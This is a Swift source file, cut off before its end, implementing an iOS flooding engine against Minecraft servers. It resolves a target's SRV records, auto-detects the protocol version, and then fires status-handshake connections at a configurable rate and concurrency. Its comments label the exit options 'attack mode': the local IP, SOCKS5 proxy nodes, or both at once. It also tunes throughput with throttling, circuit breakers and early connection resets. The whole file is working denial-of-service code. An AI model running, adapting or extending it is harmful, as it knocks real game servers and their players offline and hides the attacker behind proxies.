import Combine
import Darwin
import Foundation

// MARK: - 对外快照

struct NodeStat: Identifiable {
    let ip: String
    var ok: Int
    var fail: Int
    var id: String { ip }
}

/// 一个通道 = 一条出口。直连通道一条，每个填好的 SOCKS5 节点各一条。
struct LaneStat: Identifiable {
    let id: String
    let name: String
    let kind: String
    var started = 0
    var ok = 0
    var timeout = 0
    var reset = 0
    var other = 0
    /// 因并发打满而触发降速的次数（不再丢弃请求）
    var throttles = 0
    var bytesIn = 0
    var bytesOut = 0
    var alive = 0
    var peakAlive = 0
    /// 被「停止 / 熔断」强行打断、既没成功也没失败的在途请求
    var aborted = 0
    var rttMin = Double.infinity
    var rttAvg = 0.0
    var rttMax = 0.0
    var cps = 0.0
    var factor = 1.0
    var capCPS = 0.0
    var capAlive = 0
    var dead = false
    var lastError: String?

    var answered: Int { ok + timeout + reset + other }
    var successRate: Double { answered > 0 ? Double(ok) / Double(answered) : 0 }
}

/// 单个节点的连通性测试结果（会同步到主页）
struct NodeTest {
    enum State: Equatable { case idle, running, ok, fail }
    var state: State = .idle
    var message = ""
    var rtt: Double?
    var protocolSeen: Int32?
    var online: Int?
    var at = Date.distantPast

    var busy: Bool { state == .running }
}

struct FloodSnapshot {
    var running = false
    var phase = "空闲"
    var started = 0
    var ok = 0
    var timeout = 0
    var reset = 0
    var other = 0
    /// 因并发打满而触发降速的次数（不再丢弃请求）
    var throttles = 0
    var bytesIn = 0
    var bytesOut = 0
    /// 被「停止 / 熔断」强行打断、既没成功也没失败的在途请求
    var aborted = 0
    var peakAlive = 0
    var rttMin = Double.infinity
    var rttAvg = 0.0
    var rttMax = 0.0
    var elapsed = 0.0
    var factor = 1.0
    var protocolID: Int32 = -1
    var nodes: [NodeStat] = []
    var srvLines: [String] = []
    var log: [String] = []
    var cps = 0.0
    var mbps = 0.0
    var mode = ""
    var lanes: [LaneStat] = []
    var tests: [UUID: NodeTest] = [:]
    var finishedAt: Date?

    var answered: Int { ok + timeout + reset + other }
    var successRate: Double {
        answered > 0 ? Double(ok) / Double(answered) : 0
    }
    var timeoutRate: Double {
        answered > 0 ? Double(timeout) / Double(answered) : 0
    }
}

// MARK: - 引擎

final class FloodEngine: ObservableObject {

    /// 攻击模式：出口只用本机 / 只用代理 / 两者一起打
    enum AttackMode: String, CaseIterable, Identifiable {
        case local
        case proxy
        case both

        var id: String { rawValue }

        var title: String {
            switch self {
            case .local: return "本机 IP"
            case .proxy: return "代理 IP"
            case .both: return "本机 + 代理"
            }
        }

        var detail: String {
            switch self {
            case .local: return "只有一条直连通道，和以前的版本完全一致。"
            case .proxy: return "每个填好的 SOCKS5 节点各开一条通道，本机不出流量。"
            case .both: return "直连一条 + 每个节点一条，同时压。"
            }
        }
    }

    enum CloseMode: String, CaseIterable, Identifiable {
        case graceful
        case rst
        var id: String { rawValue }
        var title: String {
            switch self {
            case .graceful: return "graceful（补 Ping/Pong）"
            case .rst: return "rst（立刻重置，省下行）"
            }
        }
    }

    struct Config {
        /// 并发上限的硬边界：每条在途连接占一个线程，超过这个数 iOS 上会明显卡顿
        static let maxAliveCeiling = 512

        var host = ""
        var port: UInt16 = 25565
        var cps: Double = 20
        var duration: Double = 10        // 0 = 不限（前台跑到手动停）
        var maxAlive = 32
        var timeout: Double = 5
        var closeMode: CloseMode = .graceful
        var partialBytes = 512
        var useSRV = true
        var dnsServers = ["223.5.5.5", "8.8.8.8", "1.1.1.1"]
        var protocolID: Int32 = 0        // 0 = 自动探测

        // 新增：出口模式与代理节点
        var mode: AttackMode = .local
        var proxies: [Socks5.Node] = []
        /// true = 主页的 CPS / 并发上限是「总目标」，按通道数均分；
        /// false = 每个通道各用一整套参数（总压力 = 参数 × 通道数）
        var splitParams = true
    }

    enum ProbeOutcome {
        case ok(bytes: Int, rtt: Double, protocolSeen: Int32?)
        case timeout
        case reset
        case failure(String)
    }

    /// 单条通道的运行状态。所有可变字段都只在持锁或 stateQueue 上改。
    private final class Lane {
        let id: String
        let name: String
        let kind: String
        let proxy: Socks5.Node?

        var gate = DispatchSemaphore(value: 1)
        var timer: DispatchSourceTimer?
        var timerGen = 0

        var capCPS: Double = 20
        var capAlive = 32

        var started = 0
        var ok = 0
        var timeout = 0
        var reset = 0
        var other = 0
        var throttles = 0
        /// 上一次因并发满降速的时刻，避免同一波堵车被连续减半几十次
        var lastThrottleAt = Date.distantPast
        var bytesIn = 0
        var bytesOut = 0
        var queued = 0
        var peak = 0
        /// halt / 熔断时被强行打断的在途请求数（快照，只增不减）
        var aborted = 0

        var rttSum = 0.0
        var rttMin = Double.infinity
        var rttMax = 0.0
        var factor = 1.0

        var recent: [Bool] = []
        var recentTimeout: [Bool] = []
        var lastError: String?
        var dead = false

        init(id: String, name: String, kind: String, proxy: Socks5.Node?) {
            self.id = id
            self.name = name
            self.kind = kind
            self.proxy = proxy
        }
    }

    private let stateQueue = DispatchQueue(label: "flood.state")
    private let probeQueue = DispatchQueue(label: "flood.probe", qos: .utility,
                                           attributes: .concurrent)
    private let lock = NSLock()

    private var lanes: [Lane] = []
    private var tests: [UUID: NodeTest] = [:]

    private var config = Config()
    private var nodes: [String] = []
    private var handshakeHost = ""
    /// 真实要连的 (主机, 端口) 列表：有 SRV 时是 SRV 给的 target:port，
    /// 否则是用户填的域名:端口。直连和代理都用它——SRV 端口在代理模式下同样必须生效。
    private var hubTargets: [(host: String, port: UInt16)] = []
    private var plannedProtocol: Int32 = -1
    private var running = false
    private var phase = "空闲"
    private var startDate = Date()
    private var frozenElapsed: Double?
    private var deadline: Date?
    private var finishedAt: Date?

    /// 本次运行的身份证。每轮 start 递增一次，旧一轮探针的回调凭它被丢弃。
    private var runID: UInt64 = 0
    /// 「停止」后置位，所有在途探针被 shutdown 打断并快速退出
    private var abortFlag = false
    /// 已建连、尚未关闭的 fd（所有通道共用一张表，方便停止时一起清算）
    private var inflightFDs: Set<Int32> = []

    private var perNode: [String: [Int]] = [:]
    private var srvLines: [String] = []
    private var logLines: [String] = []

    // MARK: 对外

    func snapshot() -> FloodSnapshot {
        lock.lock()
        defer { lock.unlock() }
        let elapsed = frozenElapsed ?? max(Date().timeIntervalSince(startDate), 0.001)
        var snap = FloodSnapshot()
        snap.running = running
        snap.phase = phase
        snap.elapsed = elapsed
        snap.protocolID = plannedProtocol
        snap.srvLines = srvLines
        snap.log = logLines
        snap.mode = config.mode.title
        snap.tests = tests
        snap.finishedAt = finishedAt

        var stats: [LaneStat] = []
        var started = 0, ok = 0, timeout = 0, reset = 0, other = 0
        var throttles = 0, bytesIn = 0, bytesOut = 0, peak = 0, aborted = 0
        var rttMin = Double.infinity, rttSum = 0.0, rttMax = 0.0

        for lane in lanes {
            var stat = LaneStat(id: lane.id, name: lane.name, kind: lane.kind)
            stat.started = lane.started
            stat.ok = lane.ok
            stat.timeout = lane.timeout
            stat.reset = lane.reset
            stat.other = lane.other
            stat.throttles = lane.throttles
            stat.bytesIn = lane.bytesIn
            stat.bytesOut = lane.bytesOut
            stat.alive = lane.queued
            stat.peakAlive = lane.peak
            stat.aborted = lane.aborted
            stat.rttMin = lane.rttMin
            stat.rttAvg = lane.ok > 0 ? lane.rttSum / Double(lane.ok) : 0
            stat.rttMax = lane.rttMax
            stat.cps = Double(lane.started) / elapsed
            stat.factor = lane.factor
            stat.capCPS = lane.capCPS
            stat.capAlive = lane.capAlive
            stat.dead = lane.dead
            stat.lastError = lane.lastError
            stats.append(stat)

            started += lane.started
            ok += lane.ok
            timeout += lane.timeout
            reset += lane.reset
            other += lane.other
            throttles += lane.throttles
            bytesIn += lane.bytesIn
            bytesOut += lane.bytesOut
            peak += lane.peak
            aborted += lane.aborted
            rttMin = min(rttMin, lane.rttMin)
            rttSum += lane.rttSum
            rttMax = max(rttMax, lane.rttMax)
        }

        snap.lanes = stats
        snap.started = started
        snap.ok = ok
        snap.timeout = timeout
        snap.reset = reset
        snap.other = other
        snap.throttles = throttles
        snap.bytesIn = bytesIn
        snap.bytesOut = bytesOut
        snap.peakAlive = peak
        snap.aborted = aborted
        snap.rttMin = rttMin
        snap.rttAvg = ok > 0 ? rttSum / Double(ok) : 0
        snap.rttMax = rttMax
        snap.factor = stats.map(\.factor).max() ?? 1.0
        snap.cps = Double(started) / elapsed
        snap.mbps = Double(bytesIn) * 8 / elapsed / 1_000_000
        snap.nodes = perNode
            .map { NodeStat(ip: $0.key, ok: $0.value[0], fail: $0.value[1]) }
            .sorted { ($0.ok + $0.fail) > ($1.ok + $1.fail) }
        return snap
    }

    func start(_ config: Config) {
        stateQueue.async { [weak self] in
            guard let self else { return }

            // 挡住重复点击：第一下立刻把 running 置真，后面排队的 start 直接丢弃
            if self.isRunning() {
                self.appendLog("已在运行，忽略重复的开始请求")
                return
            }

            self.stopAllTimers()
            self.abortAll()                 // 清算上一轮残留的连接
            self.resetState()               // runID += 1，计数器归零，abortFlag 复位

            var clamped = config
            clamped.maxAlive = min(max(1, config.maxAlive), Config.maxAliveCeiling)
            self.config = clamped

            // 组通道：直连 + 每个填好的节点
            let proxies = clamped.proxies.filter { $0.isValid }
            var lanes: [Lane] = []
            if clamped.mode != .proxy {
                lanes.append(Lane(id: "direct", name: "本机 IP", kind: "直连", proxy: nil))
            }
            if clamped.mode != .local {
                for node in proxies {
                    lanes.append(Lane(id: "proxy-\(node.id.uuidString)",
                                      name: node.label, kind: "代理", proxy: node))
                }
            }

            self.lock.lock()
            self.running = true
            self.phase = "解析目标…"
            self.startDate = Date()
            self.frozenElapsed = nil
            self.finishedAt = nil
            self.lanes = lanes
            self.lock.unlock()

            guard !lanes.isEmpty else {
                self.lock.lock()
                self.running = false
                self.phase = "失败：没有可用通道"
                self.lock.unlock()
                self.appendLog(clamped.mode == .proxy
                               ? "代理 IP 模式至少要有一个填好的节点（地址 + 端口）"
                               : "没有可用通道")
                return
            }

            // 目标解析：**代理模式也要做**。很多服务器只在 SRV 里给出真实端口，
            // 少了这一步代理会去连 25565，被对方直接回 rep=5「连接被拒绝」。
            let discovery = Resolver.discover(host: clamped.host,
                                              port: clamped.port,
                                              useSRV: clamped.useSRV,
                                              dnsServers: clamped.dnsServers,
                                              timeout: min(3, clamped.timeout)) { line in
                self.appendLog(line)
            }
            if self.isAborted() {
                self.appendLog("解析阶段被取消")
                return
            }
            self.config.port = discovery.port

            let srvTargets: [(host: String, port: UInt16)] = discovery.srv.map { record in
                var target = record.target
                while target.hasSuffix(".") { target.removeLast() }
                return (host: target, port: record.port)
            }
            let connectTargets: [(host: String, port: UInt16)] = srvTargets.isEmpty
                ? [(host: discovery.host, port: discovery.port)] : srvTargets

            self.lock.lock()
            self.handshakeHost = discovery.host
            self.nodes = clamped.mode == .proxy ? [] : discovery.nodes
            self.hubTargets = connectTargets
            self.srvLines = discovery.srv.map {
                "\($0.target):\($0.port)  prio \($0.priority)  weight \($0.weight)"
            }
            for ip in discovery.nodes { self.perNode[ip] = [0, 0] }
            self.lock.unlock()

            let targetText = connectTargets
                .map { "\($0.host):\($0.port)" }
                .joined(separator: "、")
            if clamped.mode == .proxy {
                self.appendLog("代理 IP 模式：目标 \(targetText)，\(proxies.count) 个节点")
            } else if discovery.nodes.isEmpty {
                self.appendLog("没有解析到 A/AAAA 记录；直连通道会全部失败，代理通道不受影响")
            } else {
                self.appendLog("目标 \(targetText)，\(discovery.nodes.count) 个地址")
            }

            var protocolID = clamped.protocolID
            if protocolID <= 0 {
                self.setPhase("探测协议号…")
                protocolID = self.detectProtocol()
                if self.isAborted() {
                    self.appendLog("协议探测阶段被取消")
                    return
                }
                self.appendLog(protocolID > 0
                               ? "协议号 \(protocolID)（自动探测）"
                               : "协议号探测失败，按 -1 未知协议继续")
            } else {
                self.appendLog("协议号 \(protocolID)（手动指定）")
            }

            let effective = self.config
            let laneCount = Double(lanes.count)
            for lane in lanes {
                lane.capCPS = effective.splitParams
                    ? max(0.5, effective.cps / laneCount) : effective.cps
                lane.capAlive = effective.splitParams
                    ? max(1, Int((Double(effective.maxAlive) / laneCount).rounded()))
                    : effective.maxAlive
                lane.gate = DispatchSemaphore(value: lane.capAlive)
            }

            self.lock.lock()
            self.plannedProtocol = protocolID
            self.startDate = Date()
            self.frozenElapsed = nil
            self.deadline = effective.duration > 0
                ? Date().addingTimeInterval(effective.duration) : nil
            self.running = true
            self.phase = effective.duration > 0
                ? "运行中（上限 \(Int(effective.duration))s）" : "运行中（不限时）"
            self.lock.unlock()

            let summary = lanes.map { lane -> String in
                if effective.splitParams {
                    return "\(lane.name) \(String(format: "%.1f", lane.capCPS))cps/\(lane.capAlive)"
                }
                return "\(lane.name) 各 \(String(format: "%.1f", lane.capCPS))cps/\(lane.capAlive)"
            }
            self.appendLog("通道 \(lanes.count) 条：\(summary.joined(separator: "、"))")

            for lane in lanes { self.scheduleTimer(lane) }
        }
    }

    func stop() {
        // abortFlag 必须在调用线程上立刻置位：解析/协议探测阶段 stateQueue 正被
        // start 同步占着，走队列的话「停止」要等探测跑完才生效
        lock.lock()
        let active = running
        if active { abortFlag = true }
        lock.unlock()
        guard active else { return }
        stateQueue.async { [weak self] in
            guard let self else { return }
            self.halt(reason: "手动停止")
        }
    }

    // MARK: 节点连通性测试

    /// 用一条真实探针测节点：SOCKS5 握手 → 认证 → CONNECT → MC status。
    /// 结果写进 snapshot().tests，主页与节点卡片同时显示。
    func testNode(_ node: Socks5.Node, host: String, port: UInt16,
                  protocolID: Int32, timeout: TimeInterval, useSRV: Bool = true) {
        guard node.isValid else { return }
        let id = node.id
        lock.lock()
        tests[id] = NodeTest(state: .running, message: "测试中…", at: Date())
        lock.unlock()

        let target = host.trimmingCharacters(in: .whitespacesAndNewlines)
        let budgetSeconds = max(1, min(timeout, 30))

        probeQueue.async { [weak self] in
            guard let self else { return }
            if target.isEmpty {
                self.finishTest(id: id, test: NodeTest(state: .fail, message: "先填目标地址"))
                return
            }
            // 和正式压测保持一致：端口 25565 且开了 SRV 时，测连通也要用 SRV 给的真实端口，
            // 否则会出现「测连通被拒、开始却正常」这种自相矛盾的结果。
            var connectHost = target
            var connectPort = port
            if useSRV, port == 25565, !Resolver.isIPAddress(target) {
                let discovery = Resolver.discover(host: target, port: port,
                                                  useSRV: true,
                                                  dnsServers: ["223.5.5.5", "8.8.8.8"],
                                                  timeout: 2) { line in
                    self.appendLog(line)
                }
                if !discovery.srv.isEmpty {
                    var srvTarget = discovery.srv[0].target
                    while srvTarget.hasSuffix(".") { srvTarget.removeLast() }
                    connectHost = srvTarget
                    connectPort = discovery.srv[0].port
                    self.appendLog("测连通：SRV 指到 \(srvTarget):\(connectPort)")
                }
            }

            let began = Date()
            let budget = Deadline(after: budgetSeconds)

            let opened = Socks5.connect(node: node, target: connectHost,
                                        port: connectPort, deadline: budget)
            guard opened.fd >= 0 else {
                let reason = opened.error ?? "代理握手失败"
                self.appendLog("测连通 \(node.label)：\(reason)")
                self.finishTest(id: id, test: NodeTest(state: .fail, message: reason))
                return
            }
            let fd = opened.fd
            var test = NodeTest(state: .fail, message: "CONNECT 成功，但目标没有回 status")

            // 握手里的 Host 永远是用户填的原始域名（和直连逻辑一致）
            let request = MCProtocol.handshake(host: target, port: connectPort,
                                               protocolID: protocolID, nextState: 1)
                + MCProtocol.statusRequest()
            if Sockets.sendAll(fd, request, deadline: budget).sent >= 0 {
                let (lengthOpt, _) = Sockets.readVarInt(fd, deadline: budget)
                if let length = lengthOpt, length > 0, length <= 4 * 1024 * 1024,
                   case .ok(let body) = Sockets.readExactly(fd, length, deadline: budget),
                   body.first == 0 {
                    let parsed = MCProtocol.parseStatus(Array(body.dropFirst()))
                    let rtt = Date().timeIntervalSince(began) * 1000
                    var parts = [String(format: "连通 %.0f ms", rtt)]
                    if let seen = parsed.protocolID { parts.append("协议 \(seen)") }
                    if let online = parsed.online {
                        if let maxPlayers = parsed.max {
                            parts.append("在线 \(online)/\(maxPlayers)")
                        } else {
                            parts.append("在线 \(online)")
                        }
                    }
                    parts.append("\u{2192} \(connectHost):\(connectPort)")
                    test = NodeTest(state: .ok,
                                    message: parts.joined(separator: " · "),
                                    rtt: rtt,
                                    protocolSeen: parsed.protocolID,
                                    online: parsed.online)
                }
            }
            Sockets.closeGracefully(fd, drain: Deadline(after: 0.2))
            self.appendLog("测连通 \(node.label)：\(test.message)")
            self.finishTest(id: id, test: test)
        }
    }

    func clearTest(_ id: UUID) {
        lock.lock()
        tests[id] = nil
        lock.unlock()
    }

    private func finishTest(id: UUID, test: NodeTest) {
        lock.lock()
        var finished = test
        finished.at = Date()
        tests[id] = finished
        lock.unlock()
    }

    // MARK: 调度

    private func scheduleTimer(_ lane: Lane) {
        lane.timer?.cancel()
        lane.timer = nil
        lane.timerGen &+= 1
        let generation = lane.timerGen
        let interval = max(0.005, 1.0 / max(0.1, lane.capCPS) * lane.factor)
        let source = DispatchSource.makeTimerSource(queue: stateQueue)
        source.schedule(deadline: .now() + interval, repeating: interval,
                        leeway: .milliseconds(1))
        source.setEventHandler { [weak self, weak lane] in
            guard let self, let lane, lane.timerGen == generation else { return }
            self.emit(lane)
        }
        source.resume()
        lane.timer = source
    }

    private func stopTimer(_ lane: Lane) {
        lane.timer?.cancel()
        lane.timer = nil
        lane.timerGen &+= 1
    }

    private func stopAllTimers() {
        lock.lock()
        let current = lanes
        lock.unlock()
        for lane in current { stopTimer(lane) }
    }

    private func emit(_ lane: Lane) {
        guard isRunning() else { return }

        if let deadline = currentDeadline(), Date() >= deadline {
            halt(reason: "到达设定时长")
            return
        }
        if lane.dead { return }

        let context = pickContext(lane)
        guard !context.targets.isEmpty, let pick = context.targets.randomElement() else { return }
        let target = pick.host
        let targetPort = pick.port

        let gate = lane.gate
        // 唯一的并发准入点。拿不到闸门说明并发已经打满——
        // 不再丢这一次请求，而是把发射间隔翻倍（速率减半），等并发自己退下来。
        guard gate.wait(timeout: .now()) == .success else {
            throttle(lane)
            return
        }

        lock.lock()
        lane.started += 1
        lane.queued += 1
        lane.peak = max(lane.peak, lane.queued)
        lock.unlock()

        probeQueue.async { [weak self] in
            guard let self else {
                gate.signal()
                return
            }
            let outcome = self.performProbe(lane: lane, target: target,
                                            port: targetPort,
                                            host: context.host,
                                            protocolID: context.protocolID,
                                            config: context.config, runID: context.runID)
            self.releaseSlot(lane: lane, runID: context.runID)
            gate.signal()
            self.stateQueue.async {
                self.record(outcome, lane: lane, ip: target, runID: context.runID)
            }
        }

        adjustRate(lane)
    }

    private struct LaneContext {
        let targets: [(host: String, port: UInt16)]
        let host: String
        let protocolID: Int32
        let config: Config
        let runID: UInt64
    }

    private func pickContext(_ lane: Lane) -> LaneContext {
        lock.lock()
        defer { lock.unlock() }
        let targets: [(host: String, port: UInt16)]
        if lane.proxy == nil {
            // 直连：已解析好的 IP + 真实端口（SRV 时是 SRV 端口）
            targets = nodes.map { (host: $0, port: config.port) }
        } else if !hubTargets.isEmpty {
            // 代理：把 SRV 给的 target:port 交给节点去连；没有 SRV 就是域名:端口
            targets = hubTargets
        } else {
            targets = [(handshakeHost.isEmpty ? config.host : handshakeHost, config.port)]
        }
        return LaneContext(targets: targets, host: handshakeHost,
                           protocolID: plannedProtocol, config: config, runID: runID)
    }

    private func halt(reason: String) {
        stopAllTimers()
        lock.lock()
        abortFlag = true
        let fds = inflightFDs
        inflightFDs.removeAll()
        // 打断之前把在途请求记账：它们既不会成功也不会失败，
        // 不记下来的话「已发起」会比「各结果之和」大出一截，看着像丢数据
        for lane in lanes { lane.aborted += lane.queued }
        if frozenElapsed == nil {
            frozenElapsed = max(Date().timeIntervalSince(startDate), 0.001)
        }
        running = false
        phase = "已停止"
        finishedAt = Date()
        lock.unlock()

        // 逐个打断：阻塞在 poll/recv 的探针会立刻拿到 EOF/错误返回
        for fd in fds {
            shutdown(fd, SHUT_RDWR)
        }
        appendLog(reason)
    }

    /// 只让某条通道停下，其他通道继续打
    private func haltLane(_ lane: Lane, reason: String) {
        stopTimer(lane)
        lock.lock()
        lane.dead = true
        lane.lastError = reason
        let stillAlive = lanes.contains { !$0.dead }
        lock.unlock()
        appendLog("通道 \(lane.name) \(reason)")
        if !stillAlive {
            halt(reason: "所有通道都已停止")
        }
    }

    /// 只清算在途连接，不动计数（start 之后紧接着 resetState）
    private func abortAll() {
        lock.lock()
        abortFlag = true
        let fds = inflightFDs
        inflightFDs.removeAll()
        lock.unlock()
        for fd in fds {
            shutdown(fd, SHUT_RDWR)
        }
    }

    /// 并发打满时的唯一处置：把这一轮的发射间隔翻倍（= 速率减半），一条都不丢。
    /// 冷却 0.5 秒，避免同一波堵车被连续减半几十次；并发退下去之后 adjustRate 会把它收回来。
    private func throttle(_ lane: Lane) {
        lock.lock()
        let now = Date()
        guard now.timeIntervalSince(lane.lastThrottleAt) >= 0.5 else {
            lock.unlock()
            return
        }
        lane.lastThrottleAt = now
        let previous = lane.factor
        let next = min(previous * 2.0, 64.0)
        let changed = next > previous + 0.001
        if changed { lane.factor = next }
        lane.throttles += 1
        let factor = lane.factor
        let alive = lane.queued
        let cap = lane.capAlive
        lock.unlock()

        if changed { scheduleTimer(lane) }
        appendLog("通道 \(lane.name) 并发已满（\(alive)/\(cap)）：速率降到原来的 1/\(Int(factor.rounded()))")
    }

    private func adjustRate(_ lane: Lane) {
        lock.lock()
        // 窗口 120：一次 5 秒的全黑大约会灌进 45 个超时，窗口太小时会把
        // 95% 成功的正常运行直接判死
        let fail = failureRatioLocked(lane: lane, window: 120)
        let to = timeoutRatioLocked(lane: lane, window: 120)
        let samples = lane.recent.count
        let elapsed = frozenElapsed ?? Date().timeIntervalSince(startDate)
        let current = lane.factor
        let slack = lane.capAlive > 0
            ? Double(lane.queued) / Double(lane.capAlive)
            : 0
        var next = current
        if to > 0.30 || fail > 0.45 {
            next = min(current * 1.15, 64.0)
        } else if slack < 0.60 && current > 1.0 {
            // 并发已经空下来：逐步把降速倍数收回 1.0
            next = max(current * 0.85, 1.0)
        } else if to < 0.06 && fail < 0.15 {
            next = max(current * 0.92, 1.0)
        }
        let changed = abs(next - current) > 0.001
        if changed { lane.factor = next }
        // 熔断只在「先降过速、还救不回来」时才发生；
        // 另外留一条硬刹车：成功率跌破 5% 且已经跑够 10 秒，说明是真死了
        let triedSlowing = lane.throttles >= 2 || elapsed > 20
        let throttles = lane.throttles
        let slopeDeath = fail > 0.85 && to > 0.60 && triedSlowing
                         && elapsed > 5 && samples >= 60
        let totalDeath = fail > 0.95 && elapsed > 10 && samples >= 60
        let shouldFuse = slopeDeath || totalDeath
        lock.unlock()

        if changed { scheduleTimer(lane) }

        if shouldFuse {
            haltLane(lane, reason: String(format: "熔断：失败率 %.0f%%（超时 %.0f%%，已降速 %ld 次）",
                                          fail * 100, to * 100, throttles))
        }
    }

    // MARK: 单条请求

    private func performProbe(lane: Lane, target: String, port: UInt16, host: String,
                              protocolID: Int32, config: Config,
                              runID: UInt64) -> ProbeOutcome {
        let began = Date()
        // 整条探针共享一个 budget：建连（含代理握手）+ 发握手 + 读状态 + 补 Ping/Pong
        let budget = Deadline(after: config.timeout)

        let fd: Int32
        if let proxy = lane.proxy {
            // 走代理：把域名（或 IP）交给节点去连
            let opened = Socks5.connect(node: proxy, target: target,
                                        port: port, deadline: budget)
            if opened.fd < 0 {
                return .failure(opened.error ?? "代理握手失败")
            }
            fd = opened.fd
        } else {
            guard let endpoint = Sockets.endpoint(host: target, port: port,
                                                 sockType: SOCK_STREAM) else {
                return .failure("endpoint")
            }
            let opened = Sockets.openTCP(endpoint, deadline: budget)
            if opened.fd < 0 {
                return classify(opened.error)
            }
            fd = opened.fd
        }

        guard register(fd: fd, runID: runID) else {
            Sockets.resetClose(fd)
            return .failure("aborted")
        }
        var closed = false
        func closeNow() {
            if !closed {
                closed = true
                Sockets.closeGracefully(fd, drain: Deadline(after: 0.2))
            }
        }
        defer { closeNow() }
        defer { unregister(fd: fd) }        // 先从登记表摘掉，再关 fd，避免 shutdown 到已复用 fd

        let request = MCProtocol.handshake(host: host, port: port,
                                          protocolID: protocolID, nextState: 1)
            + MCProtocol.statusRequest()
        let sent = Sockets.sendAll(fd, request, deadline: budget)
        if sent.sent < 0 {
            return classify(sent.error)
        }
        lock.lock()
        lane.bytesOut += request.count + 66
        lock.unlock()

        let (lengthOpt, readError) = Sockets.readVarInt(fd, deadline: budget)
        guard let length = lengthOpt, length > 0, length <= 4 * 1024 * 1024 else {
            return readError != 0 ? classify(readError) : .failure("长度异常")
        }

        if config.partialBytes > 0, config.closeMode == .rst {
            let take = min(length, config.partialBytes)
            switch Sockets.readExactly(fd, take, deadline: budget) {
            case .ok:
                let rtt = Date().timeIntervalSince(began) * 1000
                Sockets.resetClose(fd)
                closed = true
                lock.lock(); lane.bytesIn += take; lock.unlock()
                return .ok(bytes: take, rtt: rtt, protocolSeen: nil)
            case .eof:
                return .failure("提前断开")
            case .failure(let code):
                return classify(code)
            }
        }

        let body: [UInt8]
        switch Sockets.readExactly(fd, length, deadline: budget) {
        case .ok(let bytes):
            body = bytes
        case .eof:
            return .failure("提前断开")
        case .failure(let code):
            return classify(code)
        }

        guard body.first == 0 else { return .failure("响应包 id 异常") }
        let parsed = MCProtocol.parseStatus(Array(body.dropFirst()))

        if config.closeMode == .graceful {
            let stamp = Int64(Date().timeIntervalSince1970 * 1000) & 0x7FFF_FFFF_FFFF_FFFF
            if Sockets.sendAll(fd, MCProtocol.ping(stamp), deadline: budget).sent > 0 {
                let (pongLength, _) = Sockets.readVarInt(fd, deadline: budget)
                if let pongLength, pongLength > 0, pongLength <= 64 {
                    _ = Sockets.readExactly(fd, pongLength, deadline: budget)
                }
            }
        }

        let rtt = Date().timeIntervalSince(began) * 1000
        lock.lock(); lane.bytesIn += length; lock.unlock()
        return .ok(bytes: length, rtt: rtt, protocolSeen: parsed.protocolID)
    }

    private func detectProtocol() -> Int32 {
        lock.lock()
        let lane = lanes.first
        var candidates: [(host: String, port: UInt16)] = []
        if let lane {
            if lane.proxy == nil {
                candidates = Array(nodes.prefix(4)).map { (host: $0, port: config.port) }
            } else if !hubTargets.isEmpty {
                candidates = Array(hubTargets.prefix(4))
            } else {
                candidates = [(handshakeHost.isEmpty ? config.host : handshakeHost, config.port)]
            }
        }
        let host = handshakeHost
        let probeConfig = config
        let runID = self.runID
        lock.unlock()

        guard let lane else { return -1 }
        for candidate in candidates {
            if isAborted() { return -1 }
            let outcome = performProbe(lane: lane, target: candidate.host, port: candidate.port,
                                       host: host, protocolID: -1,
                                       config: probeConfig, runID: runID)
            if case .ok(_, _, let seen) = outcome, let seen, seen > 0 {
                return seen
            }
        }
        return -1
    }

    private func classify(_ code: Int32) -> ProbeOutcome {
        switch code {
        case EAGAIN, EWOULDBLOCK, ETIMEDOUT, EINPROGRESS:
            return .timeout
        case ECONNRESET, ECONNABORTED, EPIPE, ECONNREFUSED:
            return .reset
        default:
            return .failure("errno \(code)")
        }
    }

    // MARK: 记账

    private func record(_ outcome: ProbeOutcome, lane: Lane, ip: String, runID: UInt64) {
        lock.lock()
        // 上一轮的迟到回调：不计、不扣，直接丢
        guard runID == self.runID else {
            lock.unlock()
            return
        }

        // 被 abort 打断的探针不算失败，否则「停止」会把失败率灌满并误触熔断
        if abortFlag {
            lock.unlock()
            return
        }

        let previousError = lane.lastError
        switch outcome {
        case let .ok(_, rtt, _):
            lane.ok += 1
            lane.rttSum += rtt
            lane.rttMin = min(lane.rttMin, rtt)
            lane.rttMax = max(lane.rttMax, rtt)
            if lane.proxy == nil {
                perNode[ip, default: [0, 0]][0] += 1
            }
            markLocked(lane, success: true, timedOut: false)
        case .timeout:
            lane.timeout += 1
            if lane.proxy == nil {
                perNode[ip, default: [0, 0]][1] += 1
            }
            lane.lastError = "超时"
            markLocked(lane, success: false, timedOut: true)
        case .reset:
            lane.reset += 1
            if lane.proxy == nil {
                perNode[ip, default: [0, 0]][1] += 1
            }
            lane.lastError = "连接重置/被拒"
            markLocked(lane, success: false, timedOut: false)
        case let .failure(reason):
            lane.other += 1
            lane.lastError = reason
            if lane.proxy == nil {
                perNode[ip, default: [0, 0]][1] += 1
            }
            markLocked(lane, success: false, timedOut: false)
        }
        // 错误只在「第一次出现」写进日志，避免同一种失败刷屏
        var freshError: String?
        if lane.lastError != previousError, let error = lane.lastError {
            freshError = "通道 \(lane.name) 首错：\(error)"
        }
        lock.unlock()
        if let freshError { appendLog(freshError) }
    }

    private func markLocked(_ lane: Lane, success: Bool, timedOut: Bool) {
        lane.recent.append(success)
        lane.recentTimeout.append(timedOut)
        if lane.recent.count > 500 {
            lane.recent.removeFirst(200)
            lane.recentTimeout.removeFirst(200)
        }
    }

    private func failureRatioLocked(lane: Lane, window: Int) -> Double {
        guard !lane.recent.isEmpty else { return 0 }
        let slice = lane.recent.suffix(window)
        return 1.0 - Double(slice.filter { $0 }.count) / Double(slice.count)
    }

    private func timeoutRatioLocked(lane: Lane, window: Int) -> Double {
        guard !lane.recentTimeout.isEmpty else { return 0 }
        let slice = lane.recentTimeout.suffix(window)
        return Double(slice.filter { $0 }.count) / Double(slice.count)
    }

    // MARK: 在途登记

    private func register(fd: Int32, runID: UInt64) -> Bool {
        lock.lock()
        defer { lock.unlock() }
        if abortFlag || runID != self.runID { return false }
        inflightFDs.insert(fd)
        return true
    }

    private func unregister(fd: Int32) {
        lock.lock()
        inflightFDs.remove(fd)
        lock.unlock()
    }

    /// 探针结束时扣掉一个在途名额（与 emit 里的 queued += 1 一一对应）
    private func releaseSlot(lane: Lane, runID: UInt64) {
        lock.lock()
        if runID == self.runID {
            lane.queued = max(0, lane.queued - 1)
        }
        lock.unlock()
    }

    private func currentRunID() -> UInt64 {
        lock.lock()
        defer { lock.unlock() }
        return runID
    }

    private func currentDeadline() -> Date? {
        lock.lock()
        defer { lock.unlock() }
        return deadline
    }

    private func isRunning() -> Bool {
